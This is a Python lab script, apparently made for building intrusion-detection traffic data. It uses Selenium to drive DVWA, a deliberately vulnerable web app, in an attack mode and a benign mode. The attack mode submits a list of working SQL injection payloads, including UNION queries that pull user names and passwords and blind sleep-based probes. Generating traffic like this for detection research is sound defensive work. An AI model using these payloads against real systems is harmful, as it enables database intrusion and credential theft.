#!/usr/bin/env python3
"""CIC-IDS2017 #90 lab: SQL injection against DVWA through Selenium, a short burst (lab host only).
attack : payloads typed in the User ID field of DVWA's SQL Injection page and of its Blind page, about 1 minute in all
benign : the same pages with ordinary ids, and free text with quotes and SQL words on another page
"""
import os, sys, time
sys.path.insert(0, "/lab")
from dvwa_selenium import Dvwa

MODE = os.environ.get("MODE", "attack")
time.sleep(2)
b = Dvwa()
b.setup()
if MODE == "attack":
    for p in ["1'", "1' or '1'='1", "%' or '0'='0", "1' or 1=1#", "1' order by 3#",
              "1' union select null, version()#", "1' union select user, password from users#",
              "1' UNION SELECT table_name, null FROM information_schema.tables#", "1 or 1=1"]:
        b.go("/vulnerabilities/sqli/"); b.fill("id", p); b.click("Submit"); time.sleep(1)
    for p in ["1' and 1=1#", "1' and 1=2#", "1' and sleep(2)#", "1' and substring(version(),1,1)='5'#",
              "1' AND (SELECT COUNT(*) FROM users)>0 -- "]:
        b.go("/vulnerabilities/sqli_blind/"); b.fill("id", p); b.click("Submit"); time.sleep(1)
elif MODE == "benign":
    for p in ["1", "2", "3", "4", "5"]:
        b.go("/vulnerabilities/sqli/"); b.fill("id", p); b.click("Submit"); time.sleep(2)
    for p in ["1", "3", "7"]:
        b.go("/vulnerabilities/sqli_blind/"); b.fill("id", p); b.click("Submit"); time.sleep(2)
    for p in ["O'Brien", "Rock 'n' roll and blues", "union select menu", "it's 1=1 simple", "Select or drop?"]:
        b.go("/vulnerabilities/xss_r/"); b.fill("name", p); b.submit("name"); time.sleep(2)
    b.go("/instructions.php"); b.go("/about.php")
else:
    b.quit(); sys.exit("unknown mode " + MODE)
b.quit()
print("done", MODE)
